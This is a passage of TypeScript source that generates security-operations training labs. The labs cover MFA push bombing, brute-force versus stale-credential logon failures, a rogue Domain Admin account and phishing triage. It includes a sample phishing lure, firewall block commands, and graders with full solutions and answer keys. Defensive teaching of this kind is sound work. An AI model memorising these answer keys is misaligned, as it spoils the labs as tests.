      hints: ['Failures → source → success from same source.', "grep 'Failed password' | awk '{print $(NF-3)}' | sort | uniq -c", 'Accepted password … from the attacker IP.', 'iptables -I INPUT -s IP … -j DROP ; usermod -L', cmds.join('\n')],
      solution: `SRV-WEB:\n${cmds.join('\n')}\nAttacker ${att}, compromised ${victim} at ${hhmmss(ok)}`,
      solve(t) {
        t = sh(t, 'srv', cmds);
        return { topo: t, answers: { q1: att, q2: victim, q3: hhmmss(ok), ...(hard(mode) ? { q4: '/usr/bin/wget' } : {}) }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ SOC-006
const PLACES: [string, string][] = [['RO', 'Bucharest'], ['BR', 'Sao Paulo'], ['NG', 'Lagos'], ['VN', 'Hanoi'], ['RU', 'Moscow'], ['IN', 'Mumbai']];
export const SOC006: FunctionalLab = {
  meta: labById('SOC-006')!,
  canonicalSeed: 706006,
  concept: `Identity-provider sign-in logs (Entra ID/Okta style): user, src IP, country/city, app, result, MFA outcome, device.
Impossible travel: two successful sign-ins whose distance/time implies impossible speed (San Francisco → Bucharest in 40 minutes). Common BENIGN causes: corporate VPN egress in another country, cloud proxies, mobile carriers. Always check known egress ranges before escalating.
MFA fatigue (push bombing): an attacker with the password triggers repeated push prompts until the user approves – look for several mfa=denied followed by mfa=approved from the same unusual IP.
  siem search 'index=signin user=X | sort _time | table _time src country city result mfa app'
Decide: escalate when the suspicious sign-in succeeded from an unexplained location; close as benign when it is explained (document why).`,
  takeaways: ['Check known VPN/proxy egress before calling impossible travel.', 'Denied pushes followed by an approval = MFA fatigue.', 'Document the reason for every disposition.'],
  related: ['SOC-004', 'SOC-008', 'SOC-007'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const soc = socEnv(rng, { endpoints: ['WKS-01'] });
    const [ua, ub] = rng.shuffle(soc.users);
    const hq = `${rng.pick(['73.162', '98.207', '24.5'])}.${rng.int(1, 250)}.${rng.int(1, 250)}`;
    const vpnEgress = `${rng.pick(['145.131', '84.241'])}.${rng.int(1, 250)}.${rng.int(1, 250)}`;
    const [cc, city] = rng.pick(PLACES);
    const bad = `${rng.pick(['91.215.85', '194.165.16', '5.188.206', '45.142.212'])}.${rng.int(1, 250)}`;
    const start = DAY + 14 * H;
    for (let i = 0; i < 120; i++) soc.add('signin', start + rng.int(0, 10 * H), { host: 'IdP', user: rng.pick(soc.users), src: hq, country: 'US', city: 'San Francisco', app: rng.pick(['Outlook', 'Teams', 'SharePoint', 'VPN']), result: 'success', mfa: 'approved', device: 'managed' });
    const t1 = start + rng.int(1, 4) * H;
    soc.add('signin', t1, { host: 'IdP', user: ua, src: hq, country: 'US', city: 'San Francisco', app: 'Outlook', result: 'success', mfa: 'approved', device: 'managed' });
    const denies = rng.int(4, 8);
    for (let i = 0; i < denies; i++) soc.add('signin', t1 + 30 * M + i * 45_000, { host: 'IdP', user: ua, src: bad, country: cc, city, app: 'Outlook', result: 'failure', mfa: 'denied', device: 'unknown' });
    soc.add('signin', t1 + 30 * M + denies * 45_000, { host: 'IdP', user: ua, src: bad, country: cc, city, app: 'Outlook', result: 'success', mfa: 'approved', device: 'unknown' });
    const t2 = start + rng.int(5, 8) * H;
    soc.add('signin', t2, { host: 'IdP', user: ub, src: hq, country: 'US', city: 'San Francisco', app: 'Teams', result: 'success', mfa: 'approved', device: 'managed' });
    soc.add('signin', t2 + 25 * M, { host: 'IdP', user: ub, src: vpnEgress, country: 'NL', city: 'Amsterdam', app: 'VPN', result: 'success', mfa: 'approved', device: 'managed' });
    const [aa, ab] = rng.shuffle(['AL-3101', 'AL-3102']);
    soc.alert({ id: aa, time: t1 + 40 * M, rule: 'Impossible travel', severity: 'high', user: ua, src: bad, summary: `US → ${cc} in under an hour` });
    soc.alert({ id: ab, time: t2 + 26 * M, rule: 'Impossible travel', severity: 'high', user: ub, src: vpnEgress, summary: 'US → NL in under an hour' });
    fileAt(soc.ws.sys!, '/home/student/cases/egress-ranges.txt', `# Known corporate egress addresses\n${hq}   HQ internet (San Francisco)\n${vpnEgress}   Corporate VPN concentrator – EU (Amsterdam)\n`, 0o644, 'student', 'student');
    soc.finalize();
    const tasks: Task[] = [
      { id: 'a', text: 'Disposition both impossible-travel alerts correctly: escalate the real compromise as true-positive; close the explained one as benign or false-positive.', explain: 'Check egress-ranges.txt and MFA results.', check: ({ topo }) => {
          const r1 = alertState(topo, aa, ['escalated'], ['true-positive']);
          if (!r1.pass) return r1;
          return alertState(topo, ab, ['closed'], ['benign', 'false-positive']);
        } },
      { id: 'q1', text: 'Answer: the user whose account is compromised.', explain: 'Unexplained location + success.', check: ({ answers }) => answerEq(answers, 'q1', ua, 'User') },
      { id: 'q2', text: 'Answer: the attacker IP.', explain: 'Unusual src.', check: ({ answers }) => answerEq(answers, 'q2', bad, 'IP') },
      { id: 'q3', text: 'Answer: how many MFA pushes were denied before the approval?', explain: 'MFA fatigue.', check: ({ answers }) => answerEq(answers, 'q3', denies, 'Count') },
      { id: 'q4', text: 'Answer: the attack technique shown by the MFA pattern.', explain: 'Push bombing.', check: ({ answers }) => pickAnswer(answers, 'q4', 'MFA fatigue (push bombing)') },
    ];
    const cmds = [`siem alert ${aa} --status escalated --disposition true-positive --note "success from ${cc} after ${denies} denied pushes"`, `siem alert ${ab} --status closed --disposition benign --note "corporate VPN egress (egress-ranges.txt)"`];
    return {
      seed,
      brief: `Two "impossible travel" alerts fired today (${aa}, ${ab}). Investigate each in the signin index, compare with the known corporate egress addresses (~/cases/egress-ranges.txt), and decide: escalate or close with a documented disposition.`,
      summary: `${ua} / ${bad}`,
      topology: soc.t,
      consoleDevices: ['ws'],
      tasks,
      answers: [{ id: 'q1', label: 'Compromised user' }, { id: 'q2', label: 'Attacker IP' }, { id: 'q3', label: 'Denied pushes' }, { id: 'q4', label: 'Technique', options: ['MFA fatigue (push bombing)', 'Pass-the-hash', 'SIM swapping', 'Kerberoasting'] }],
      examMinutes: 25,
      guided: [
        { title: 'Alerts', device: ANALYST, cmd: `siem alert ${aa} ; siem alert ${ab}`, body: 'Users and source IPs.' },
        { title: 'User A timeline', device: ANALYST, cmd: `siem search 'index=signin user=${ua} | sort _time | table _time src country city result mfa'`, body: 'Denied, denied, … approved.' },
        { title: 'User B', device: ANALYST, cmd: `siem search 'index=signin user=${ub} | sort _time | table _time src country app result'`, body: 'Is that IP in egress-ranges.txt?' },
        { title: 'Disposition', device: ANALYST, cmd: cmds.join(' ; '), body: 'Always add a note.' },
      ],
      hints: ['Explainable vs unexplainable.', 'cat ~/cases/egress-ranges.txt', 'Look at mfa= values for each user.', 'siem alert ID --status … --disposition …', cmds.join('\n')],
      solution: cmds.join('\n'),
      solve(t) {
        t = sh(t, 'ws', cmds);
        return { topo: t, answers: { q1: ua, q2: bad, q3: String(denies), q4: 'MFA fatigue (push bombing)' }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ SOC-007
export const SOC007: FunctionalLab = {
  meta: labById('SOC-007')!,
  canonicalSeed: 707007,
  concept: `Not every flood of failed logons is an attack.
MISCONFIGURATION signature: one account (often a service account), one source host, a perfectly regular interval (every 5 min = a scheduled job), always the same failure code (0xC000006A bad password) – typically right after a password change. Fix: update the stored credential (with the app owner); disposition benign.
BRUTE FORCE / SPRAY signature: external or unusual source, many attempts in bursts, many usernames, 0xC0000064 (user does not exist) mixed in. Contain: block the source at the edge, check for any success.
  siem search 'index=wineventlog EventCode=4625 | stats count dc(user) values(status) min(_time) max(_time) by src'
  … | sort _time | delta _time as gap      (regular gaps = automation)`,
  takeaways: ['Regular interval + one account + one host = stale credential.', 'Bursts + many usernames + 0xC0000064 = attack.', 'Block attackers at the edge; fix misconfigurations with the owner.'],
  related: ['SOC-004', 'SOC-005', 'SOC-018'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const soc = socEnv(rng, { servers: [{ name: 'APP-SRV', id: 'app' }, { name: 'JUMP01', id: 'jump', services: [['xrdp', 3389]] }], internet: [{ name: 'INET-HOST-1', id: 'att' }, { name: 'INET-HOST-2', id: 'other' }] });
    const start = DAY + 2 * H;
    logonNoise(soc, [{ name: 'JUMP01', ip: soc.ip('jump') }], start, 12 * H, 60);
    const svc = rng.pick(['svc_backup', 'svc_sql', 'svc_report']);
    const app = soc.ip('app');
    const chg = start + rng.int(1, 3) * H;
    for (let t = chg + 2 * M; t < start + 12 * H; t += 5 * M) soc.add('wineventlog', t, { host: 'DC01', EventCode: 4625, LogonType: 3, user: svc, src: app, status: '0xC000006A', message: 'An account failed to log on' });
    const att = soc.ip('att');
    const bt = start + rng.int(5, 9) * H;
    const tried = ['administrator', 'admin', 'scanner', 'test', 'backup', ...soc.users.slice(0, 4)];
    for (let i = 0; i < 60; i++) {
      const u = tried[i % tried.length];
      soc.add('wineventlog', bt + i * 4000, { host: 'JUMP01', EventCode: 4625, LogonType: 10, user: u, src: att, status: soc.users.includes(u) ? '0xC000006A' : '0xC0000064', message: 'An account failed to log on' });
    }
    const [ab, asv] = rng.shuffle(['AL-4101', 'AL-4102']);
    soc.alert({ id: ab, time: bt + 3 * M, rule: 'Excessive failed logons', severity: 'high', host: 'JUMP01', src: att, summary: '60 failures in 4 minutes' });
    soc.alert({ id: asv, time: chg + 30 * M, rule: 'Excessive failed logons', severity: 'medium', user: svc, src: app, summary: 'Repeated failures for a service account' });
    fileAt(soc.ws.sys!, `/home/student/cases/CHG-${rng.int(1000, 9999)}.txt`, `Change record\nCompleted: ${iso(chg)}\nSummary: quarterly password rotation for ${svc} (Active Directory)\nOwner: application team\nNote: consuming applications must be updated with the new credential.\n`, 0o644, 'student', 'student');
    soc.finalize();
    const tasks: Task[] = [
      { id: 'alerts', text: 'Disposition both alerts: the attack escalated as true-positive; the misconfiguration closed as benign (add a note).', explain: 'Compare patterns.', check: ({ topo }) => {
          const r = alertState(topo, ab, ['escalated'], ['true-positive']);
          return r.pass ? alertState(topo, asv, ['closed'], ['benign']) : r;
        } },
      { id: 'block', text: 'Block the attacking source at EDGE-FW: it can no longer reach JUMP01 RDP (3389); other internet hosts and SOC-WS still can.', explain: 'iptables FORWARD on EDGE-FW.', check: ({ topo }) => {
          if (reach(topo, 'att', soc.ip('jump'), 3389)) return failR('The attacker still reaches JUMP01:3389.');
          if (!reach(topo, 'other', soc.ip('jump'), 3389)) return failR('Other internet hosts can no longer reach JUMP01 – block only the attacker.');
          if (!reach(topo, 'ws', soc.ip('jump'), 3389)) return failR('SOC-WS can no longer reach JUMP01.');
          return pass('Attacker blocked at the edge.');
        } },
      { id: 'q1', text: 'Answer: the host whose stale credential causes the regular failures.', explain: 'Source of svc failures.', check: ({ answers }) => (['APP-SRV', app].includes((answers.q1 ?? '').trim().toUpperCase()) ? pass('Correct.') : failR('Host: not the source of the regular failures.')) },
      { id: 'q2', text: 'Answer: the interval (minutes) between those failures.', explain: 'delta _time.', check: ({ answers }) => answerEq(answers, 'q2', 5, 'Minutes') },
      { id: 'q3', text: 'Answer: what does status 0xC0000064 mean?', explain: 'No such user.', check: ({ answers }) => pickAnswer(answers, 'q3', 'The user name does not exist') },
    ];
    const cmds = [`siem alert ${ab} --status escalated --disposition true-positive --note "RDP brute force from ${att}"`, `siem alert ${asv} --status closed --disposition benign --note "stale ${svc} credential on APP-SRV after password rotation"`];
    const fwCmds = [`sudo iptables -I FORWARD -s ${att} -j DROP`];
    return {
      seed,
      brief: `Two "excessive failed logons" alerts are in the queue (${ab}, ${asv}). One is an attack, one is a misconfiguration – the change records in ~/cases may help. Work out which is which, disposition both, and block the attacker at EDGE-FW without cutting off anyone else.`,
      summary: `${att} / ${svc}`,
      topology: soc.t,
      consoleDevices: ['ws', 'fw'],
      tasks,
      answers: [{ id: 'q1', label: 'Misconfigured host' }, { id: 'q2', label: 'Interval (minutes)' }, { id: 'q3', label: '0xC0000064', options: ['The user name does not exist', 'Wrong password', 'Account locked', 'Clock skew'] }],
      examMinutes: 30,
      guided: [
        { title: 'Patterns', device: ANALYST, cmd: "siem search 'index=wineventlog EventCode=4625 | stats count dc(user) as users values(status) by src'", body: 'One source: one user, one code. The other: many users, two codes.' },
        { title: 'Regularity', device: ANALYST, cmd: `siem search 'index=wineventlog user=${svc} | sort _time | delta _time as gap | head 5 | table _time src gap'`, body: 'Gap in seconds.' },
        { title: 'Context', device: ANALYST, cmd: 'cat ~/cases/CHG-*.txt', body: 'Password rotated just before the failures began.' },
        { title: 'Block', device: 'EDGE-FW', cmd: fwCmds[0], body: 'Source-specific rule at the top of FORWARD.' },
      ],
      hints: ['Compare interval, user count and status codes.', 'delta _time shows automation.', 'The change record explains one of them.', 'iptables -I FORWARD -s IP -j DROP on EDGE-FW', `SOC-WS:\n${cmds.join('\n')}\nEDGE-FW:\n${fwCmds[0]}`],
      solution: `SOC-WS:\n${cmds.join('\n')}\nEDGE-FW:\n${fwCmds[0]}`,
      solve(t) {
        t = sh(t, 'ws', cmds);
        t = sh(t, 'fw', fwCmds);
        return { topo: t, answers: { q1: 'APP-SRV', q2: '5', q3: 'The user name does not exist' }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ SOC-008
export const SOC008: FunctionalLab = {
  meta: labById('SOC-008')!,
  canonicalSeed: 708008,
  concept: `Attackers who gain a foothold often create their own account and give it privileges (persistence + privilege escalation).
Events (Security log on the DC):
  4720 user account created (subject = who created it, target = new account)
  4722 enabled · 4738 changed · 4724 password reset
  4728 member added to a global security group (e.g. Domain Admins) · 4732 local group · 4756 universal group
  4672 special privileges assigned at logon (admin logon) · 4624 logon (where did it go?)
Build a timeline: who created it, when (out of hours?), what privileges it received, where it logged on. Then recommend: disable the rogue account, reset the creator's credentials (it is compromised), review everything both accounts touched.`,
  takeaways: ['4720 → 4728 → 4624/4672 = created, privileged, used.', 'The creator account is compromised too.', 'A timeline turns events into a story.'],
  related: ['SOC-006', 'SOC-016', 'WIN-005'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const soc = socEnv(rng, { endpoints: ['WKS-01', 'WKS-02'], servers: [{ name: 'DC01', id: 'dc', os: 'windows' }, { name: 'FILE01', id: 'file', os: 'windows' }, { name: 'SQL01', id: 'sql', os: 'windows' }] });
    const start = DAY + 8 * H;
    logonNoise(soc, [{ name: 'FILE01', ip: soc.ip('file') }, { name: 'SQL01', ip: soc.ip('sql') }], start - 8 * H, 20 * H, 70);
    const admin = 'it.admin';
    const hire = rng.pick(['n.patel', 'r.silva', 'k.olsen']);
    soc.add('wineventlog', start + 2 * H, { host: 'DC01', EventCode: 4720, user: hire, subject: admin, message: 'A user account was created' });
    soc.add('wineventlog', start + 2 * H + 40_000, { host: 'DC01', EventCode: 4728, user: hire, subject: admin, group: 'Sales', message: 'A member was added to a security-enabled global group' });
    const creator = rng.pick(soc.users);
    const rogue = rng.pick(['svc_update', 'sqlsvc2', 'helpdesk2', 'adm_temp']);
    const n0 = DAY + rng.int(1, 4) * H + rng.int(0, 59) * M;
    const wks = rng.pick(['WKS-01', 'WKS-02']);
    const first = rng.pick(['FILE01', 'SQL01']);
    const second = first === 'FILE01' ? 'SQL01' : 'FILE01';
    const key = [
      soc.add('wineventlog', n0, { host: 'DC01', EventCode: 4624, LogonType: 10, user: creator, src: soc.ip(wks === 'WKS-01' ? 'e0' : 'e1'), status: '0x0', message: 'An account was successfully logged on' }),
      soc.add('wineventlog', n0 + 6 * M, { host: 'DC01', EventCode: 4720, user: rogue, subject: creator, message: 'A user account was created' }),
      soc.add('wineventlog', n0 + 7 * M, { host: 'DC01', EventCode: 4728, user: rogue, subject: creator, group: 'Domain Admins', message: 'A member was added to a security-enabled global group' }),
      soc.add('wineventlog', n0 + 21 * M, { host: first, EventCode: 4624, LogonType: 3, user: rogue, src: soc.ip(wks === 'WKS-01' ? 'e0' : 'e1'), status: '0x0', message: 'An account was successfully logged on' }),
      soc.add('wineventlog', n0 + 21 * M + 1000, { host: first, EventCode: 4672, user: rogue, message: 'Special privileges assigned to new logon' }),
      soc.add('wineventlog', n0 + 48 * M, { host: second, EventCode: 4624, LogonType: 3, user: rogue, src: soc.ip(wks === 'WKS-01' ? 'e0' : 'e1'), status: '0x0', message: 'An account was successfully logged on' }),
    ];
    soc.alert({ id: 'AL-5001', time: n0 + 8 * M, rule: 'User added to privileged group', severity: 'critical', user: rogue, host: 'DC01', summary: `${rogue} added to Domain Admins` });
    soc.finalize();
    const need = [key[1], key[2], key[3], ...(hard(mode) ? [key[0], key[5]] : [])];
    const tasks: Task[] = [
      { id: 'tl', text: `Write ~/cases/acct-timeline.csv: one line per event "UTC ISO time,EventCode,description" in chronological order, covering at least ${rogue}'s creation, its addition to the privileged group and its first logon${hard(mode) ? ', plus the creator\'s logon to DC01 and the logon to the second server' : ''}.`, explain: 'Times must match the events (ISO, e.g. 2026-11-18T02:13:00Z).', check: ({ topo }) => {
          const rows = fileText(topo, 'ws', '/home/student/cases/acct-timeline.csv').split('\n').map((l) => l.split(',').map((x) => x.trim())).filter((r) => /^\d{4}-/.test(r[0] ?? ''));
          const times = rows.map((r) => Date.parse(r[0]));
          for (let i = 1; i < times.length; i++) if (!(times[i] >= times[i - 1])) return failR('The timeline is not in chronological order.');
          for (const e of need) if (!rows.some((r) => Date.parse(r[0]) === e._time && r[1] === String(e.EventCode))) return failR(`Missing event ${e.EventCode} at ${iso(e._time)}.`);
          return pass('Timeline complete and ordered.');
        } },
      { id: 'alert', text: 'Escalate AL-5001 as a true positive.', explain: 'siem alert …', check: ({ topo }) => alertState(topo, 'AL-5001', ['escalated'], ['true-positive']) },
      { id: 'q1', text: `Answer: which account created ${rogue}?`, explain: '4720 subject.', check: ({ answers }) => answerEq(answers, 'q1', creator, 'Account') },
      { id: 'q2', text: 'Answer: the group it was added to.', explain: '4728 group.', check: ({ answers }) => answerEq(answers, 'q2', 'Domain Admins', 'Group') },
      { id: 'q3', text: `Answer: the first server ${rogue} logged on to.`, explain: '4624 host.', check: ({ answers }) => answerEq(answers, 'q3', first, 'Host') },
      { id: 'q4', text: 'Answer: recommended response.', explain: 'Both accounts.', check: ({ answers }) => pickAnswer(answers, 'q4', 'Disable the new account, reset the creator’s credentials and review both accounts’ activity') },
    ];
    const csv = need.slice().sort((a, b) => a._time - b._time).map((e) => `${iso(e._time)},${e.EventCode},${e.message}`);
    const cmds = [`printf '%s\\n' ${csv.map((x) => sq(x)).join(' ')} > ~/cases/acct-timeline.csv`, 'siem alert AL-5001 --status escalated --disposition true-positive'];
    return {
      seed,
      brief: `AL-5001: a new account, ${rogue}, was added to Domain Admins – at night. IT created one new account today (${hire}, in Sales) through the normal process; ${rogue} is not in any ticket. Reconstruct what happened from the wineventlog index: who created ${rogue}, when, what privileges it got and where it went. Write the timeline and escalate.`,
      summary: `${creator} → ${rogue}`,
      topology: soc.t,
      consoleDevices: ['ws'],
      tasks,
      answers: [{ id: 'q1', label: 'Creator' }, { id: 'q2', label: 'Group' }, { id: 'q3', label: 'First server' }, { id: 'q4', label: 'Response', options: ['Disable the new account, reset the creator’s credentials and review both accounts’ activity', 'Delete the new account and close the alert', 'Reset only the new account’s password', 'Wait for a second alert'] }],
      examMinutes: 30,
      guided: [
        { title: 'Account lifecycle', device: ANALYST, cmd: "siem search 'index=wineventlog EventCode IN (4720,4728,4732) | sort _time | table _time EventCode user subject group'", body: 'Two creations – one by IT in hours, one at night.' },
        { title: 'Where did it go?', device: ANALYST, cmd: `siem search 'index=wineventlog user=${rogue} | sort _time | table _time host EventCode LogonType src'`, body: '4624 + 4672 = admin logon.' },
        { title: 'The creator', device: ANALYST, cmd: `siem search 'index=wineventlog user=${creator} EventCode=4624 | sort _time | table _time host LogonType src'`, body: 'RDP to the DC just before.' },
        { title: 'Timeline', device: ANALYST, cmd: 'nano ~/cases/acct-timeline.csv', body: 'ISO time,EventCode,description – oldest first.' },
      ],
      hints: ['4720 → 4728 → 4624/4672.', 'The subject field is who did it.', 'Use the exact _time values (ISO).', '--csv output can be pasted.', cmds.join('\n')],
      solution: `${csv.join('\n')}\n${cmds[1]}`,
      solve(t) {
        t = sh(t, 'ws', cmds);
        return { topo: t, answers: { q1: creator, q2: 'Domain Admins', q3: first, q4: 'Disable the new account, reset the creator’s credentials and review both accounts’ activity' }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ SOC-009
export const SOC009: FunctionalLab = {
  meta: labById('SOC-009')!,
  canonicalSeed: 709009,
  concept: `Phishing triage:
1. Indicators: sender domain vs display name (look-alikes), urgency/threats, credential or payment requests, links whose real domain differs from the text, unexpected attachments (.html, .iso, .zip, macro documents).
2. Analyse SAFELY: read the raw .eml as text; never click; never open attachments on your workstation – hash them (sha256sum) and use sandboxes/intel.
3. Scope: who else received it (email gateway logs: same sender/subject/message-id), who CLICKED (proxy logs to the link domain), who entered credentials.
4. Share IOCs DEFANGED so nobody clicks: hxxps://evil[.]test/login  (defang / refang helpers).
5. Respond: purge from mailboxes, block the domain, reset passwords of users who submitted credentials.`,
  takeaways: ['Check the real sender domain and real link target.', 'Scope via mail-gateway and proxy logs.', 'Defang IOCs when sharing.'],
  related: ['SOC-010', 'SOC-011', 'SEC-001'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const soc = socEnv(rng, { endpoints: ['WKS-01', 'WKS-02', 'WKS-03', 'WKS-04', 'WKS-05'] });
    const corp = rng.pick(['acme.example', 'contoso.example', 'northwind.example']);
    const bad = rng.pick(BAD_DOMAINS.filter((d) => /office|msft|secure|invoice/.test(d)));
    const url = `https://${bad}/auth/login?session=${rng.int(100000, 999999)}`;
    const subject = rng.pick(['Action required: your password expires today', 'Mailbox storage full – verify now', 'Unusual sign-in activity – confirm your account']);
    const files = rng.shuffle(['msg1.eml', 'msg2.eml', 'msg3.eml', 'msg4.eml']);
    const phish = files[0];
    const s = soc.ws.sys!;
    const eml = (from: string, to: string, subj: string, body: string, extra = '') => `Return-Path: <${from.match(/<(.*)>/)?.[1] ?? from}>\nFrom: ${from}\nTo: ${to}\nSubject: ${subj}\nDate: Wed, 18 Nov 2026 08:${rng.int(10, 59)}:00 +0000\nMessage-ID: <${rng.int(1e6, 9e6)}@${(from.match(/@([^>]+)/) ?? ['', corp])[1]}>\nMIME-Version: 1.0\n${extra}Content-Type: text/plain\n\n${body}\n`;
    const rcpt = rng.shuffle(soc.users).slice(0, rng.int(5, 8));
    const mid = `<${rng.int(1e7, 9e7)}.${rng.int(100, 999)}@${bad}>`;
    fileAt(s, `/home/student/mail/${phish}`, eml(`"IT Service Desk" <helpdesk@${bad}>`, `${rcpt[0]}@${corp}`, subject, `Dear user,\n\nYour password will expire in 2 hours. To keep access to email you must re-validate now:\n\n  Validate account: ${url}\n\nFailure to act will result in account suspension.\n\nIT Service Desk`, 'X-Attachment: Password_Policy.html\n').replace(/Message-ID: <[^>]+>/, `Message-ID: ${mid}`), 0o644, 'student', 'student');
    fileAt(s, `/home/student/mail/${files[1]}`, eml(`"Payroll" <payroll@${corp}>`, `${rcpt[1]}@${corp}`, 'November payslips are available', 'Hi team,\n\nNovember payslips are available in the HR portal as usual (bookmark: https://hr.' + corp + ').\n\nPayroll'), 0o644, 'student', 'student');
    fileAt(s, `/home/student/mail/${files[2]}`, eml(`"Vendor News" <news@docs.vendor.example>`, `${rcpt[2]}@${corp}`, 'Product update: version 5.2 released', 'Release notes: https://docs.vendor.example/release-5-2'), 0o644, 'student', 'student');
    fileAt(s, `/home/student/mail/${files[3]}`, eml(`"${soc.users[9]}" <${soc.users[9]}@${corp}>`, `${rcpt[3]}@${corp}`, 'Lunch Friday?', 'Pizza place at noon?'), 0o644, 'student', 'student');
    const start = DAY + 8 * H;
    proxyNoise(soc, [0, 1, 2, 3, 4].map((i) => ({ ip: soc.ip(`e${i}`), user: soc.users[i] })), start, 8 * H, 150);
    for (let i = 0; i < 60; i++) soc.add('email', start + rng.int(-6 * H, 8 * H), { host: 'MAIL-GW', from: `${rng.pick(['news', 'noreply', 'support'])}@${rng.pick(['docs.vendor.example', 'github.example', corp])}`, to: `${rng.pick(soc.users)}@${corp}`, subject: rng.pick(['Weekly digest', 'Build passed', 'Meeting notes', 'Invoice #4411']), message_id: `<${rng.int(1e7, 9e7)}@mail>`, action: 'delivered', spf: 'pass', dkim: 'pass' });
    const want = rcpt.map((u, i) => Number(soc.add('email', start + 3 * M + i * 2000, { host: 'MAIL-GW', from: `helpdesk@${bad}`, to: `${u}@${corp}`, subject, message_id: mid, action: 'delivered', spf: 'fail', dkim: 'none' }).eid));
    const clickers = rcpt.slice(0, rng.int(1, 3));
    clickers.forEach((u, i) => {
      const ip = soc.ip(`e${i % 5}`);
      soc.add('proxy', start + (20 + i * 9) * M, { host: 'PROXY', src: ip, user: u, domain: bad, url, method: 'GET', status: 200, bytes_out: 600, bytes_in: 18000, category: 'uncategorized' });
      soc.add('proxy', start + (21 + i * 9) * M, { host: 'PROXY', src: ip, user: u, domain: bad, url: `https://${bad}/auth/submit`, method: 'POST', status: 302, bytes_out: 900, bytes_in: 300, category: 'uncategorized' });
    });
    soc.finalize();
    const def = `${bad.replace(/\.(\w+)$/, '[.]$1')}`;
    const tasks: Task[] = [
      { id: 'scope', text: 'Save a search named phish-recipients returning exactly the mail-gateway deliveries of the phishing message.', explain: 'index=email message_id=… or from=… subject=…', check: ({ topo }) => savedEvents(topo, 'phish-recipients', want) },
      { id: 'iocs', text: `Write ~/cases/phish-iocs.txt listing the phishing domain and URL DEFANGED (no live links in the file).`, explain: 'defang < file', check: ({ topo }) => {
          const c = fileText(topo, 'ws', '/home/student/cases/phish-iocs.txt');
          if (!c.includes(def)) return failR(`phish-iocs.txt does not contain the defanged domain (${def}).`);
          if (c.includes(bad) || /https?:\/\//i.test(c)) return failR('phish-iocs.txt contains a live (clickable) domain or URL – defang everything.');
          if (!/hxxps?:\/\//i.test(c)) return failR('Include the defanged URL (hxxps://…).');
          return pass('IOCs recorded safely.');
        } },
      { id: 'q1', text: 'Answer: which file in ~/mail is the phishing email?', explain: 'Look-alike domain + urgency + link.', check: ({ answers }) => answerEq(answers, 'q1', phish, 'File') },
      { id: 'q2', text: 'Answer: how many users received it?', explain: 'phish-recipients.', check: ({ answers }) => answerEq(answers, 'q2', rcpt.length, 'Count') },
      { id: 'q3', text: 'Answer: how many users submitted credentials (POST to the phishing site)?', explain: 'index=proxy domain=… method=POST', check: ({ answers }) => answerEq(answers, 'q3', clickers.length, 'Count') },
      ...(hard(mode) ? [{ id: 'q4', text: 'Answer: the correct first response for users who submitted credentials.', explain: 'Reset + revoke sessions.', check: ({ answers }: { answers: Record<string, string> }) => pickAnswer(answers, 'q4', 'Reset their passwords and revoke active sessions') }] : []),
    ];
    const cmds = [`siem save phish-recipients ${sq(`index=email message_id="${mid}"`)}`, `printf '%s\\n' ${sq(bad)} ${sq(url)} | defang > ~/cases/phish-iocs.txt`];
    return {
      seed,
      brief: `Users reported four emails (~/mail/*.eml). Determine which one is phishing – read them as text, do not click anything. Then scope the campaign: who received it (index=email), who visited and who submitted credentials (index=proxy). Record the IOCs for the block list, defanged.`,
      summary: `${phish} / ${bad}`,
      topology: soc.t,
      consoleDevices: ['ws'],
      tasks,
      answers: [{ id: 'q1', label: 'Phishing file' }, { id: 'q2', label: 'Recipients' }, { id: 'q3', label: 'Credential submissions' }, ...(hard(mode) ? [{ id: 'q4', label: 'Response for submitters', options: ['Reset their passwords and revoke active sessions', 'Reimage their laptops', 'Send them training only', 'Nothing – the site is blocked now'] }] : [])],
      examMinutes: 30,
      guided: [
        { title: 'Read safely', device: ANALYST, cmd: 'head -12 ~/mail/*.eml', body: 'Display name vs real domain; urgency; link target.' },
        { title: 'Scope', device: ANALYST, cmd: `siem search 'index=email from=helpdesk@${bad} | table _time to subject message_id'`, body: 'Same message-id = same campaign.' },
        { title: 'Clicks', device: ANALYST, cmd: `siem search 'index=proxy domain=${bad} | table _time user src method url'`, body: 'GET = visited; POST = submitted.' },
        { title: 'IOCs', device: ANALYST, cmd: cmds[1], body: 'Defanged for the ticket.' },
      ],
      hints: ['Sender domain, urgency, link.', 'grep -l "Validate" ~/mail/*.eml', 'message_id ties deliveries together.', 'defang turns . into [.] and http into hxxp', cmds.join('\n')],
      solution: `${cmds.join('\n')}\nPhish: ${phish}; ${rcpt.length} recipients; ${clickers.length} submitted credentials`,
      solve(t) {
        t = sh(t, 'ws', cmds);
        return { topo: t, answers: { q1: phish, q2: String(rcpt.length), q3: String(clickers.length), ...(hard(mode) ? { q4: 'Reset their passwords and revoke active sessions' } : {}) }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ SOC-010
export const SOC010: FunctionalLab = {
  meta: labById('SOC-010')!,
  canonicalSeed: 710010,
  concept: `Email headers are read BOTTOM-UP: each relay adds a Received: line on top, so the lowest Received is closest to the true origin ("from HOST (… [IP])").
Authentication-Results (added by your gateway):
  SPF  – is the sending IP authorised for the envelope sender (Return-Path / smtp.mailfrom) domain? pass/fail/softfail/none
  DKIM – is there a valid signature from domain d=? pass/fail/none
  DMARC – does SPF or DKIM pass AND align with the visible From: domain? pass/fail (policy p=none|quarantine|reject)
Spoofing red flags: From shows your CEO/your domain but DMARC fails; Return-Path and Reply-To point to another domain; first-hop IP unrelated to your mail provider. A mail can pass SPF for a look-alike domain and still be malicious – alignment is what DMARC checks.`,
  takeaways: ['Read Received headers bottom-up for the origin.', 'DMARC = SPF/DKIM pass + alignment with From.', 'Mismatched Reply-To/Return-Path = classic BEC spoofing.'],
  related: ['SOC-009', 'SOC-011', 'NET-016'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const soc = socEnv(rng, { endpoints: ['WKS-01'] });
    const corp = rng.pick(['acme.example', 'contoso.example', 'northwind.example']);
    const look = rng.pick(['acme-corp-mail.test', 'contoso-exec.test', 'northwlnd.test', 'ceo-office-mail.test']);
